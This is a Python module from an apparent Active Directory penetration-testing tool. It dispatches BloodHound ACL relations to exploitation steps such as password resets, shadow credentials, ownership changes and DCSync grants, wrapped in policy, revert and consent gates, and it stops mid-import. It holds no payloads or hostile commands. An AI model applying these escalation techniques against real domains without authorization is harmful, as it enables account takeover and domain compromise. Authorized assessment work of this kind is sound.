"""ACL/ACE step execution helpers.

This module centralizes the mapping between BloodHound ACL/ACE relationships
stored in ``attack_graph.json`` and the corresponding ADscan exploitation
wrappers on the shell.

It is intentionally shared by multiple interactive flows:
- executing an attack path (Phase 2, ask_for_user_privs, etc.)
- (future) direct execution from `enumerate_user_aces` without duplicating logic
"""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from dataclasses import dataclass
from typing import Any, Iterable

from rich.prompt import Confirm, Prompt
from rich.text import Text

from adscan_internal import print_info, print_warning, telemetry
from adscan_internal.rich_output import (
    BRAND_COLORS,
    mark_sensitive,
    markup_object_label,
    print_info_debug,
    print_panel,
    print_info_verbose,
    print_system_change_warning,
    strip_sensitive_markers,
)
from adscan_internal.services.attack_graph_service import (
    get_node_by_label,
    infer_directory_object_enabled_state,
    resolve_netexec_target_for_node_label,
)
from adscan_internal.services.directory_change_consent import (
    CHANGE_CLASS_ACCOUNT_ENABLED,
    CHANGE_CLASS_OBJECT_RESTORED,
    confirm_directory_change,
)
from adscan_internal.services.user_takeover_ladder import (
    relation_grants_key_credential_write,
    relation_grants_spn_write,
)
from adscan_internal.services.password_reset_target import (
    relation_grants_password_reset,
)
from adscan_core.rich_output import print_exception
from adscan_core.scan_policy.execution import REASON_ASSESSMENT_START_CREDENTIAL


def set_last_execution_outcome(shell: Any, outcome: dict[str, Any] | None) -> None:
    """Persist the last execution outcome on the shell for follow-up UX."""
    setattr(shell, "_last_ace_execution_outcome", outcome)


def _set_last_ace_execution_outcome(shell: Any, outcome: dict[str, Any] | None) -> None:
    """Backwards-compatible wrapper for ACE-specific callers."""
    set_last_execution_outcome(shell, outcome)


def get_last_execution_outcome(shell: Any) -> dict[str, Any] | None:
    """Return and clear the last execution outcome stored on the shell."""
    outcome = getattr(shell, "_last_ace_execution_outcome", None)
    if isinstance(outcome, dict):
        setattr(shell, "_last_ace_execution_outcome", None)
        return dict(outcome)
    setattr(shell, "_last_ace_execution_outcome", None)
    return None


def get_last_ace_execution_outcome(shell: Any) -> dict[str, Any] | None:
    """Backwards-compatible wrapper for ACE-specific callers."""
    return get_last_execution_outcome(shell)


def _consume_group_membership_operation_outcome(shell: Any) -> dict[str, Any]:
    """Return one temporary add-member outcome emitted by the exploit wrapper."""
    outcome = get_last_execution_outcome(shell) or {}
    if str(outcome.get("key") or "").strip().lower() != "group_membership_operation":
        return {}
    return outcome


def record_ace_step_failure_reason(shell: Any, reason: str | None) -> None:
    """Record the concrete cause of an ACE-step failure for the caller to surface.

    Dedicated one-way channel (separate from the execution-outcome dict, which
    drives the credential handoff / cleanup registration) that the attack-path
    executor reads after ``execute_ace_step`` returns ``False``. It threads the
    real cause into the operator halt warning, the ``path_aborted`` telemetry
    event, and the debug log — so a halted GenericWrite / ACE step is
    diagnosable instead of logging no cause at all.
    """
    cleaned = (reason or "").strip()
    setattr(shell, "_last_ace_failure_reason", cleaned or None)


def consume_ace_step_failure_reason(shell: Any) -> str | None:
    """Return and clear the last recorded ACE-step failure reason."""
    reason = getattr(shell, "_last_ace_failure_reason", None)
    setattr(shell, "_last_ace_failure_reason", None)
    return reason if isinstance(reason, str) and reason.strip() else None


def record_ace_step_unproven_outcome(
    shell: Any, *, reason: str, reason_code: str
) -> None:
    """Record that the ACE step acted but did not prove its effect.

    The third outcome between ``True`` (proven, ``success``) and a failure
    (``False``, the primitive was rejected): the step DID what it could (for
    the GPO Immediate Task plant, the write to the GPO took) yet the effect the
    route depends on was not observed. The executor reads it after
    ``execute_ace_step`` and settles the step at ``attempted`` with this cause
    instead of ``failed``, so the report says what was proven and what was not.
    """
    cleaned = (reason or "").strip()
    if not cleaned:
        setattr(shell, "_last_ace_unproven_outcome", None)
        return
    setattr(
        shell,
        "_last_ace_unproven_outcome",
        {"reason": cleaned, "reason_code": str(reason_code or "").strip()},
    )


def consume_ace_step_unproven_outcome(shell: Any) -> dict[str, str] | None:
    """Return and clear the last recorded unproven-effect outcome."""
    outcome = getattr(shell, "_last_ace_unproven_outcome", None)
    setattr(shell, "_last_ace_unproven_outcome", None)
    return dict(outcome) if isinstance(outcome, dict) and outcome.get("reason") else None


def _ace_step_failed(shell: Any, reason: str) -> bool:
    """Record ``reason`` as the ACE step's definitive failure cause; return ``False``.

    Single exit helper for every ``execute_ace_step`` failure whose cause is known
    here: it retains the cause on the shell (for the executor to surface in the
    halt warning + ``path_aborted`` event) AND drops a debug line at the return
    point so ``adscan.debug.log`` and the session recording carry the cause. Use
    it in place of a bare ``return False`` wherever a concrete reason exists.
    The reason is bracket-free and marked sensitive so it is markup-safe and
    telemetry-safe (see the Rich square-bracket rule).
    """
    record_ace_step_failure_reason(shell, reason)
    cleaned = (reason or "").strip()
    if cleaned:
        print_info_debug(f"ace step failed: {mark_sensitive(cleaned, 'detail')}")
    return False


#: Branches that perform exactly the technique their relation names. They are
#: gated on that relation at dispatch, because the dispatcher is also reached
#: with a relation that is not the path step's own: AllExtendedRights remapped
#: by target class, and the control-escalation ladder's writeowner / writedacl /
#: addmember rungs. For a top-level step the path gate already allowed the same
#: relation, so the check is a no-op there.
_SINGLE_TECHNIQUE_RELATIONS: frozenset[str] = frozenset(
    {
        "dcsync",
        "readgmsapassword",
        "readlapspassword",
        "addself",
        "addmember",
        "writedacl",
        "writeowner",
        "writespn",
        "addkeycredentiallink",
    }
)


def _chained_technique_refused(
    shell: Any, technique: str, context: "AceStepContext"
) -> bool:
    """True when the scan policy excludes ``technique`` (refusal recorded once).

    The caller returns ``None``: a technique the policy keeps from running is
    neither a success nor a failure of the step.
    """
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_chained_technique,
        mark_step_not_executed,
    )

    if gate_chained_technique(
        shell, technique, via_relation=context.relation, target=context.to_label
    ):
        return False
    # Every caller returns before performing anything, so the step ran nothing:
    # the executor represents it as a step the policy excluded.
    mark_step_not_executed(shell, technique)
    return True


def _technique_refused(
    shell: Any, check_id: str, context: "AceStepContext", *, writes: bool = True
) -> bool:
    """True when the step must not run technique ``check_id`` (refusal recorded).

    Two questions, both answered by the shared SSOTs from the resolved policy
    (decided before the attack phase, never re-verified here): whether the scan
    policy enables the technique (``gate_chained_check``), and, for a technique
    that writes, whether its change was known before the scan to be undoable
    or the user turned the technique on themselves
    (``technique_revert_permitted``: the technique's registry revert rights,
    plus the right to undo a directory change on an AdminSDHolder-protected
    target). The caller returns ``None``: nothing was performed.
    """
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_chained_check,
        mark_step_not_executed,
        technique_revert_permitted,
    )

    if not gate_chained_check(
        shell, check_id, via_relation=context.relation, target=context.to_label
    ):
        mark_step_not_executed(shell, check_id=check_id)
        return True
    if writes and not technique_revert_permitted(
        shell,
        check_id,
        domain=context.target_domain or context.domain,
        target=context.to_label,
        protected_target=context.target_protected,
    ):
        return True
    return False


def _add_member_refused(shell: Any, context: "AceStepContext") -> bool:
    """The "Add members to groups" gate: technique, revert, then the account effect.

    Adding an account that already exists to a Tier 0 group (stamped privilege
    tier or ``adminCount``, directory data) is the "Add an existing account to a
    protected (Tier 0) group" switch: its Audit default is off, because removing
    the member later leaves SDProp's mark on the account.
    """
    from adscan_core.scan_policy.account_effects import (  # noqa: PLC0415
        EFFECT_GRANT_TIER0_TO_EXISTING,
    )
    from adscan_internal.services.account_effect_gate import (  # noqa: PLC0415
        account_effect_permitted,
    )
    from adscan_internal.services.acl_technique_model import ADD_MEMBER  # noqa: PLC0415

    if _technique_refused(shell, ADD_MEMBER, context):
        return True
    if context.target_tier0 and not account_effect_permitted(
        shell,
        EFFECT_GRANT_TIER0_TO_EXISTING,
        domain=context.target_domain or context.domain,
        target=context.to_label,
        check_id=ADD_MEMBER,
    ):
        return True
    return False


def _replication_grant_refused(shell: Any, context: "AceStepContext") -> bool:
    """Refuse the replication grant on the domain unless both techniques run.

    The grant is "Grant replication rights on the domain (DCSync)"; it exists
    only to serve DCSync, so it is refused before the DACL is touched when the
    policy excludes either.
    """
    from adscan_internal.services.acl_technique_model import (  # noqa: PLC0415
        GRANT_REPLICATION_RIGHTS,
    )

    if _technique_refused(shell, GRANT_REPLICATION_RIGHTS, context):
        return True
    return _chained_technique_refused(shell, "dcsync", context)


def _grant_ou_inheritance(shell: Any, context: "AceStepContext") -> Any:
    """Write the inheritable full-control ACE on the OU (directory DN)."""
    return shell.exploit_generic_all_ou(
        context.domain,
        context.exec_username,
        context.exec_password,
        context.target_sam_or_label,
        context.target_domain,
        followup_after=False,
        target_dn=context.target_dn,
    )


def _exploit_ou_inheritance(shell: Any, context: "AceStepContext") -> Any:
    """OU inheritance abuse: technique gate, then the inheritable ACE."""
    from adscan_internal.services.acl_technique_model import (  # noqa: PLC0415
        OU_INHERITANCE_ABUSE,
    )

    if _technique_refused(shell, OU_INHERITANCE_ABUSE, context):
        return None
    return _grant_ou_inheritance(shell, context)


def _protected_target_refused(shell: Any, context: "AceStepContext") -> bool:
    """On an AdminSDHolder-protected target, the revert gate for this right.

    The user and computer helpers choose among several techniques; each is
    gated by its own switch inside them. What the protection adds is the same
    for all of them: undoing a change on the object needs an account that
    holds the right on its own. The refusal names the first enabled technique.
    """
    if not context.target_protected:
        return False
    from adscan_internal.services.acl_technique_model import (  # noqa: PLC0415
        candidate_techniques,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        check_excluded,
        technique_revert_permitted,
    )

    candidates = candidate_techniques(context.relation, context.target_kind)
    enabled = [cid for cid in candidates if not check_excluded(shell, cid)]
    if not enabled:
        return False  # the helper refuses by policy and names them
    return not technique_revert_permitted(
        shell,
        enabled[0],
        domain=context.target_domain or context.domain,
        target=context.to_label,
        protected_target=True,
    )


def _technique_explicitly_enabled(shell: Any, check_id: str) -> bool:
    """Whether the active policy turns ``check_id`` on explicitly (by id or family)."""
    from adscan_core.scan_policy import gate  # noqa: PLC0415

    policy = gate.active_policy(shell)
    return check_id in (getattr(policy, "explicit_on_ids", None) or ())


def _owner_change_refused(shell: Any, context: "AceStepContext") -> bool:
    """The revert gate for taking ownership of an object (the WriteOwner rung).

    The account that takes ownership cannot give it back: WriteOwner only lets
    an account make itself the owner, and assigning the original owner again
    needs SeRestorePrivilege on the domain controllers (revert right
    ``restore_object_owner``, declared for the ``owner_changed`` kind in
    ``safeguard_profile.CLEANUP_ACCOUNT_REVERT_RIGHTS``). So, exactly like every
    other change only a cleanup account can undo, the ownership change runs when
    the cleanup account was verified, before the attack phase, to hold that
    right in every in-scope domain, when the policy lists such changes for
    manual cleanup, when the user turned a technique it serves on themselves,
    or when no policy is in force; then it runs and is reported for manual
    removal if nobody can undo it. Nothing is re-verified here (a
    definition-time answer). A refusal marks the step not executed with
    the ``revert_not_permitted`` reason, naming the technique the ownership
    would have served.
    """
    from adscan_core.reporting.attack_path_execution_events import (  # noqa: PLC0415
        NOT_EXECUTED_REVERT_NOT_PERMITTED,
    )
    from adscan_internal.services import cleanup_taxonomy as _tax  # noqa: PLC0415
    from adscan_internal.services.acl_technique_model import (  # noqa: PLC0415
        candidate_techniques,
    )
    from adscan_internal.services.revert_permission import (  # noqa: PLC0415
        cleanup_write_permitted,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        mark_step_not_executed,
    )

    techniques = candidate_techniques(context.relation, context.target_kind)
    if cleanup_write_permitted(
        shell,
        domain=context.target_domain or context.domain,
        kinds=(_tax.KIND_OWNER_CHANGED,),
        surface="attack_path",
        target=context.to_label,
        # An explicit "on" for a technique the ownership serves always runs.
        check_id=next(
            (t for t in techniques if _technique_explicitly_enabled(shell, t)),
            "",
        ),
    ):
        return False
    mark_step_not_executed(
        shell,
        check_id=techniques[0] if techniques else "step:writeowner",
        reason=NOT_EXECUTED_REVERT_NOT_PERMITTED,
    )
    return True


#: Relations that, on a USER target, obtain that account: a password reset
#: (ForceChangePassword, and AllExtendedRights / GenericAll / Owns through it),
#: shadow credentials (AddKeyCredentialLink, GenericWrite, GenericAll), a
#: targeted roast (WriteSPN, GenericWrite) and the owner / DACL grants that end
#: in one of those. On the account the assessment runs as, every one of them is
#: refused: a reset changes the operator's own password mid-scan, and shadow
#: credentials or an SPN add a way to sign in as, or roast, an account the
#: client handed over. The step validates nothing the hand-over did not already
#: give, so how an attacker would obtain it is mapped, not performed.
_START_ACCOUNT_REFUSED_RELATIONS: frozenset[str] = frozenset(
    {
        "genericall",
        "genericwrite",
        "addkeycredentiallink",
        "writespn",
        "forcechangepassword",
        "allextendedrights",
        "owns",
        "writeowner",
        "writedacl",
    }
)


def _refuse_takeover_of_start_account(
    shell: Any, *, relation: str, context: "AceStepContext"
) -> bool:
    """Refuse a takeover of the account the assessment runs as. True when refused.

    The decision reads the start-principal SSOT
    (:func:`post_compromise_validation.is_assessment_start_account`), the same
    one the annotation labels the step from. The step is NOT executed: the
    outcome ``assessment_start_credential`` lets the executor settle it with that
    reason and continue the route as the starting account (the assessment's own
    material), so the route reads partial with the reason on the step.
    """
    if str(relation or "").strip().lower() not in _START_ACCOUNT_REFUSED_RELATIONS:
        return False
    if str(context.target_kind or "").strip().lower() != "user":
        return False
    from adscan_internal.services.post_compromise_validation import (  # noqa: PLC0415
        is_assessment_start_account,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        relation_excluded,
    )

    # Policy first: when the policy excludes the relation, its own gate refuses
    # the step with the policy reason, which wins.
    if relation_excluded(shell, str(relation or "").strip().lower()):
        return False

    if not is_assessment_start_account(
        shell, context.target_domain, context.target_sam_or_label
    ):
        return False
    from adscan_internal.services.password_reset_target import (  # noqa: PLC0415
        held_secret_for_account,
    )

    target_user = _normalize_account(context.target_sam_or_label)
    print_info(
        f"{context.relation} not executed: {mark_sensitive(target_user, 'user')} is the "
        "account this assessment runs as, so how an attacker would obtain it is "
        "mapped, not performed."
    )
    start_secret = held_secret_for_account(
        shell, domain=context.target_domain, account=target_user
    )
    set_last_execution_outcome(
        shell,
        {
            "key": REASON_ASSESSMENT_START_CREDENTIAL,
            "relation": relation,
            "domain": context.domain,
            "target_domain": context.target_domain,
            "compromised_user": target_user,
            "credential": start_secret.secret if start_secret else "",
            "credential_type": (
                "hash" if start_secret is not None and start_secret.is_hash else "password"
            ),
        },
    )
    return True


def _normalize_account(value: str) -> str:
    name = strip_sensitive_markers(str(value or "")).strip()
    if "\\" in name:
        name = name.split("\\", 1)[1]
    if "@" in name:
        name = name.split("@", 1)[0]
    return name.strip().lower()




def _sanitize_prompt_account(value: str) -> str:
    """Normalize an account value captured from interactive prompts."""
    return strip_sensitive_markers(str(value or "")).strip()


def _node_kind(node: dict[str, Any] | None) -> str:
    if not isinstance(node, dict):
        return "Unknown"
    kind = node.get("kind") or node.get("labels") or node.get("type")
    if isinstance(kind, list) and kind:
        return str(kind[0])
    if isinstance(kind, str) and kind:
        return kind
    return "Unknown"


def _node_props(node: dict[str, Any] | None) -> dict[str, Any]:
    if not isinstance(node, dict):
        return {}
    props = node.get("properties")
    return props if isinstance(props, dict) else {}


def _infer_target_enabled(
    shell: Any,
    *,
    domain: str,
    target_kind: str,
    to_node: dict[str, Any] | None,
    to_label: str,
) -> tuple[bool | None, str]:
    """Infer whether a target is enabled using node metadata plus workspace fallbacks."""
    try:
        return infer_directory_object_enabled_state(
            shell,
            domain=domain,
            principal_name=_node_sam_or_label(to_node, to_label),
            principal_kind=target_kind,
            node=to_node,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_target = mark_sensitive(
            _normalize_account(_node_sam_or_label(to_node, to_label)) or to_label,
            "user",
        )
        marked_domain = mark_sensitive(domain, "domain")
        print_info_debug(
            "[ace-context] enabled-state fallback failed: "
            f"domain={marked_domain} target={marked_target} "
            f"reason={mark_sensitive(str(exc), 'detail')}"
        )
        return None, "fallback_error"


def _node_domain(node: dict[str, Any] | None) -> str | None:
    """Return a graph node's ``properties.domain`` lowercased, or ``None``.

    Thin wrapper over the shared TARGET-axis primitive
    :func:`~adscan_internal.services.attack_step_domain_resolution.node_domain_raw`
    — RAW graph truth, the ``"wellknown"`` placeholder is NOT normalized here (ACE
    stays byte-identical; the target-domain ladder normalizes the placeholder
    itself). One reader of ``properties.domain`` across the executor.
    """
    from adscan_internal.services.attack_step_domain_resolution import (
        node_domain_raw,
    )

    return node_domain_raw(node)


def _node_sam_or_label(node: dict[str, Any] | None, fallback: str) -> str:
    props = _node_props(node)
    sam = props.get("samaccountname")
    if isinstance(sam, str) and sam.strip():
        return sam.strip()
    label = fallback.strip()
    return label


def _node_object_sid(node: dict[str, Any] | None) -> str | None:
    """Return the node's objectSid (normalized to the ``S-1-...`` prefix) or None.

    The SID is the unambiguous identity for resolving a tombstone DN — it is
    preserved across AD Recycle Bin deletion. Mirrors the collector's node keying
    (``object_id`` == SID) and the graph-layer ``objectid``/``objectId`` keys.
    """
    if not isinstance(node, dict):
        return None
    props = _node_props(node)
    for value in (
        props.get("objectid"),
        props.get("objectId"),
        node.get("objectid"),
        node.get("objectId"),
        node.get("object_id"),
    ):
        if isinstance(value, str) and value.strip():
            sid = value.strip()
            idx = sid.upper().find("S-1-")
            if idx != -1:
                sid = sid[idx:]
            if sid.upper().startswith("S-1-"):
                return sid.upper()
    return None


def _resolve_domain_password(shell: object, domain: str, username: str) -> str | None:
    domains_data = getattr(shell, "domains_data", None)
    if not isinstance(domains_data, dict):
        return None
    domain_data = domains_data.get(domain)
    if not isinstance(domain_data, dict):
        return None
    creds = domain_data.get("credentials")
    if not isinstance(creds, dict):
        return None
    normalized_target = _normalize_account(username)
    if not normalized_target:
        return None
    for stored_user, stored_credential in creds.items():
        if _normalize_account(str(stored_user or "")) != normalized_target:
            continue
        if not isinstance(stored_credential, str):
            return None
        candidate = stored_credential.strip()
        return candidate or None
    return None


def _pick_execution_user(
    *,
    summary: dict[str, Any],
    context_username: str | None,
    from_label: str,
    from_node: dict[str, Any] | None,
) -> str | None:
    if context_username:
        normalized = _normalize_account(context_username)
        if normalized:
            return normalized
    applies_to = summary.get("applies_to_users")
    if isinstance(applies_to, list):
        for user in applies_to:
            if isinstance(user, str) and user.strip():
                normalized = _normalize_account(user)
                if normalized:
                    return normalized
    if _node_kind(from_node).lower() == "user":
        normalized = _normalize_account(from_label)
        if normalized:
            return normalized
    return None


# Well-known SIDs that are NOT enumerable member-list groups — every
# authenticated principal is effectively a member. A source step whose principal
# is one of these is controlled by ANY owned principal, so there is no member set
# to intersect. Domain Users / Domain Computers are deliberately NOT here: they
# carry real member lists (the membership SSOT merges the implicit primary-group
# membership) and resolve through the normal group-member intersection.
_WELLKNOWN_ALL_PRINCIPALS_STEMS: frozenset[str] = frozenset(
    {
        "everyone",
        "authenticated users",
        "users",
    }
)


def _source_label_stem(from_label: str | None) -> str:
    """Return the lowercased ``DOMAIN\\``-stripped, ``@realm``-stripped stem."""
    raw = str(from_label or "").strip()
    if "\\" in raw:
        raw = raw.split("\\", 1)[1]
    if "@" in raw:
        raw = raw.split("@", 1)[0]
    return raw.strip().lower()


# Domain-wide broad groups whose membership is EVERY domain principal of the
# relevant type. Unlike the well-known SIDs above these DO carry a real member
# list (the membership SSOT merges the implicit primary-group), so when that list
# is available it is authoritative. They matter only for the INDETERMINATE case:
# when no membership snapshot is available, a missing list must NOT over-block a
# legitimate Domain Users step — every owned domain principal is a member. A
# NON-broad group (Administrators, Domain Admins) with the same indeterminate
# state stays locked, because a false "actionable" on a Tier-0 group is the
# dangerous direction.
_BROAD_DOMAIN_SOURCE_STEMS: frozenset[str] = _WELLKNOWN_ALL_PRINCIPALS_STEMS | frozenset(
    {
        "domain users",
        "domain computers",
    }
)


def _source_identity_sid(
    from_label: str | None,
    *,
    sid: str | None,
    shell: Any,
    domain: str | None,
) -> str:
    """The source's SID: the one supplied, else the snapshot's for the label."""
    from adscan_internal.services.builtin_principal_identity import (  # noqa: PLC0415
        label_sid,
        normalize_sid,
    )

    resolved = normalize_sid(sid)
    if resolved:
        return resolved
    if shell is not None and domain:
        try:
            return label_sid(shell, domain, from_label)
        except Exception:  # noqa: BLE001 - the name stem still applies
            return ""
    return normalize_sid(str(from_label or "").split("@", 1)[0])


def is_wellknown_all_principals_source(
    from_label: str | None,
    *,
    sid: str | None = None,
    shell: Any = None,
    domain: str | None = None,
) -> bool:
    """Return whether ``from_label`` is a well-known "all principals" SID group.

    These (Everyone / Authenticated Users / BUILTIN Users) are not enumerable
    member-list groups: every authenticated principal is a member, so any owned
    principal legitimately acts as the source.

    Decided by SID first (``sid``, or the membership snapshot's SID for the
    label when ``shell``/``domain`` are given), because BUILTIN Users carries a
    localized name on a domain created in another language. The English name
    stem is kept as an addition for graphs that carry no SID.
    """
    from adscan_internal.services.builtin_principal_identity import (  # noqa: PLC0415
        is_all_principals_sid,
    )

    if is_all_principals_sid(
        _source_identity_sid(from_label, sid=sid, shell=shell, domain=domain)
    ):
        return True
    return _source_label_stem(from_label) in _WELLKNOWN_ALL_PRINCIPALS_STEMS


def is_broad_domain_source(
    from_label: str | None,
    *,
    sid: str | None = None,
    shell: Any = None,
    domain: str | None = None,
) -> bool:
    """Return whether ``from_label`` is a broad domain-wide group.

    The well-known "all principals" SIDs PLUS Domain Users / Domain Computers
    (RID 513 / 515). Used only as an INDETERMINATE-membership fallback: any
    owned principal is a member of one of these, so a missing snapshot must not
    over-block it. Decided by SID first, the English name stem as an addition.
    """
    from adscan_internal.services.builtin_principal_identity import (  # noqa: PLC0415
        is_broad_domain_sid,
    )

    if is_broad_domain_sid(
        _source_identity_sid(from_label, sid=sid, shell=shell, domain=domain)
    ):
        return True
    return _source_label_stem(from_label) in _BROAD_DOMAIN_SOURCE_STEMS


def source_ownership_bucket(relation: str | None) -> str:
    """Classify how a step's SOURCE principal must be controlled to act.

    Returns:
        ``"carry_forward"`` — a post-exploitation technique chained off a prior
        access edge (``EdgeKind.DERIVED``: DumpLSA/DumpSAM/xp_cmdshell/linked-
        server/token-theft/coercion/…). The acting credential is the session
        carried forward from the completed access step, never ownership of the
        source host.

        ``"own_source"`` — every other executable relation (access/auth edges AND
        control/ACL/delegation/escalation edges). Actionable only when ADscan
        controls the source principal by its ACTUAL type (own the user, own a real
        group member, or own the computer-account credential).

    The discriminator is the RELATION — NOT the source object type. A COMPUTER
    source lands in ``own_source`` for ``AllowedToDelegate`` (own ``SRV01$``) and
    in ``carry_forward`` for ``DumpLSA`` (carried session), decided purely by the
    relation. Two relation facts put a step in ``carry_forward``:

    * its ``EdgeKind`` is ``DERIVED`` (a post-ex technique chained off an access
      edge), or
    * it runs inside a session on its SOURCE host
      (:func:`relation_runs_in_source_host_session`: the dump family,
      ``HasSession`` and ``PasswordInFile``). The rule: a step that acts on a host
      reached through an access step runs as the principal holding that access in
      the path, never as the host's computer account. ``HasSession`` is an
      ``AUTH`` edge (the path engine chains it off a local-admin arrival), so
      keying the bucket on ``EdgeKind`` alone put it in ``own_source`` and refused
      the proven foothold (release gate 14.0.0).
    """
    from adscan_internal.services.edge_kind import (  # noqa: PLC0415
        EdgeKind,
        classify_edge_kind,
    )
    from adscan_internal.services.execution_credential_scope import (  # noqa: PLC0415
        relation_runs_in_source_host_session,
    )

    if classify_edge_kind(relation) is EdgeKind.DERIVED:
        return "carry_forward"
    if relation_runs_in_source_host_session(str(relation or "")):
        return "carry_forward"
    return "own_source"


def _group_member_sams(shell: Any, domain: str, from_label: str | None) -> set[str] | None:
    """Return the lowercased sAMAccountNames of a group's direct+nested members.

    Group membership is the SOURCE OF TRUTH for who can act as a group
    ``from_label``. Reuses the membership SSOT (``build_group_member_index`` over
    the cached ``membership_snapshot``) so the actor resolver, the stale-context
    guard, and the readiness predicate all agree.

    Returns a set (possibly empty for a real empty group / a non-group label when
    the snapshot HAS data), or ``None`` when membership is **indeterminate** — no
    snapshot data is available, so callers must NOT treat "not found" as "not a
    member" (that would drop a legitimate explicit-context principal).
    """
    label = str(from_label or "").strip()
    if not label:
        return set()
    try:
        from adscan_internal.services.attack_paths_core import (  # noqa: PLC0415
            build_group_member_index,
        )
        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
            load_membership_snapshot,
        )

        snapshot = load_membership_snapshot(shell, domain)
        user_members, computer_members, has_principals = build_group_member_index(
            snapshot,
            domain,
            include_computers=True,
        )
        if not has_principals:
            return None
        from_label_norm = label.upper()
        member_labels: set[str] = set()
        member_labels.update(user_members.get(from_label_norm, set()) or set())
        member_labels.update(computer_members.get(from_label_norm, set()) or set())
        sams: set[str] = set()
        for member in member_labels:
            sam = str(member or "").strip().split("@", 1)[0].strip().lower()
            if sam:
                sams.add(sam)
        return sams
    except Exception as exc:  # noqa: BLE001 — membership lookup is best-effort
        telemetry.capture_exception(exc)
        return None


def resolve_source_node_kind(shell: Any, domain: str, from_label: str | None) -> str:
    """Return the principal kind of a step's SOURCE label, lowercased.

    The executor's entry to the principal-kind SSOT
    (:func:`adscan_internal.services.principal_kind.resolve_principal_kind`):
    ``user`` / ``group`` / ``computer`` / another graph kind, from the attack-graph
    node first and the membership snapshot second. Returns ``""`` when neither
    knows the label; callers must read that as *indeterminate*, never as "not a
    group" and never as "a user" because of what the name looks like.

    It exists as a named helper because the answer decides whether an owned
    principal may act for the step at all, and every consumer must reach the
    same answer: :func:`resolve_execution_candidates` derives it here when a
    caller does not supply one, so the ownership gate and the executor cannot
    disagree about a step the gate already approved.
    """
    from adscan_internal.services.principal_kind import (  # noqa: PLC0415
        resolve_principal_kind,
    )

    # The principal-kind SSOT: graph node kind, then the membership snapshot,
    # then unknown. Never the label's shape. This module's ``get_node_by_label``
    # is passed so the executor and its tests share one lookup seam.
    return resolve_principal_kind(shell, domain, from_label, get_node=get_node_by_label)


def _label_matches_step_source(step: dict[str, Any], from_label: str) -> bool:
    """Return whether ``step``'s source label is the one being resolved."""
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    step_from = str(details.get("from") or "").strip()
    if not step_from:
        return False
    return step_from.upper() == from_label.strip().upper()


def resolve_step_relation(summary: dict[str, Any] | None, from_label: str | None) -> str:
    """Return the relation of the step in ``summary`` sourced at ``from_label``.

    The companion of :func:`resolve_source_node_kind` for the second argument
    every dispatch call site omits. The relation decides whether a carried
    session legitimately stays the actor (a post-exploitation ``carry_forward``
    edge) or the source principal must be owned by its own type — so deriving
    the node kind WITHOUT the relation would silently drop the carried context
    on every post-ex step, which is a self-loop on the COMPUTER it runs against.

    Resolution is deliberately conservative: an attack path is a simple chain,
    so a source label identifies its step uniquely. When several steps share the
    label and disagree on the relation, this returns ``""`` (indeterminate)
    rather than guessing, which leaves the caller on the pre-existing
    ``own_source`` default.
    """
    label = str(from_label or "").strip()
    if not label or not isinstance(summary, dict):
        return ""
    steps = summary.get("steps")
    if not isinstance(steps, list):
        return ""
    actions = {
        str(step.get("action") or "").strip()
        for step in steps
        if isinstance(step, dict) and _label_matches_step_source(step, label)
    }
    actions.discard("")
    if len(actions) != 1:
        return ""
    return actions.pop()


def _exec_user_memo_key(domain: str, from_label: str | None) -> tuple[str, str]:
    """Key the per-run execution-user selection memo by (domain, source principal).

    Keyed on the SOURCE principal (not the relation/target) so the operator's
    "which owned member of this group do I act as" decision is asked ONCE per run
    and reused for every step and every resolver call that acts from the same
    source — collapsing the repeat "Select a user to execute this step" prompts.
    """
    return (str(domain or "").lower(), _normalize_account(from_label or ""))


def _get_exec_user_memo(shell: Any, key: tuple[str, str]) -> str | None:
    """Return the memoized chosen principal for this step's source, if any."""
    memo = getattr(shell, "_attack_step_exec_user_memo", None)
    if isinstance(memo, dict):
        value = memo.get(key)
        return value if isinstance(value, str) and value else None
    return None


def _set_exec_user_memo(shell: Any, key: tuple[str, str], value: str) -> None:
    """Memoize the operator's chosen principal for this step's source (per run)."""
    memo = getattr(shell, "_attack_step_exec_user_memo", None)
    if not isinstance(memo, dict):
        memo = {}
        try:
            shell._attack_step_exec_user_memo = memo  # type: ignore[attr-defined]
        except Exception:  # noqa: BLE001 — best-effort; memo is a UX nicety
            return
    memo[key] = value


def reset_execution_user_memo(shell: Any) -> None:
    """Clear the per-run execution-user selection memo.

    Called once at the start of an attack-path execution run so the operator's
    memoized choices do not silently carry across separate runs — each run
    re-asks (at most once per source) rather than reusing a stale prior choice.
    """
    try:
        shell._attack_step_exec_user_memo = {}  # type: ignore[attr-defined]
    except Exception:  # noqa: BLE001 — best-effort
        pass


# Principals that exist in nearly every domain, hold nothing worth exercising,
# and frequently sort early in credential-capture order. They stay candidates
# (a step with nothing else to try may still want them) but never lead. This is
# a tail-sink, NOT the ranking: the ranking below is what stops the next stale
# service account from leading, which no name list could.
_LOW_VALUE_ACCOUNT_STEMS: frozenset[str] = frozenset(
    {
        "guest",
        "krbtgt",
        "defaultaccount",
        "anonymous",
        "wdagutilityaccount",
    }
)

# Cache of {sAMAccountName: transitive group labels} per membership snapshot.
# Keyed by the snapshot's identity AND holding a reference to it, so an entry
# can never be served to a different snapshot that reused a freed id().
_PRINCIPAL_GROUP_CLOSURE_CACHE: dict[
    tuple[int, str], tuple[dict[str, Any], dict[str, set[str]]]
] = {}
_PRINCIPAL_GROUP_CLOSURE_CACHE_LIMIT = 4


def _principal_group_closures(shell: Any, domain: str) -> dict[str, set[str]]:
    """Return ``{sAMAccountName: transitive group labels}`` for the domain.

    Built by inverting the membership SSOT's group->members index
    (``build_group_member_index``), which already expands nested ancestors and
    merges the implicit primary group, so the values ARE the transitive closure.
    Never hand-roll a MemberOf walk here (``CLAUDE.md`` § Group membership).

    Returns an empty mapping when no membership snapshot is available — the
    caller must degrade to "privilege unknown", never to "no privilege".
    """
    try:
        from adscan_internal.services.attack_paths_core import (  # noqa: PLC0415
            build_group_member_index,
        )
        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
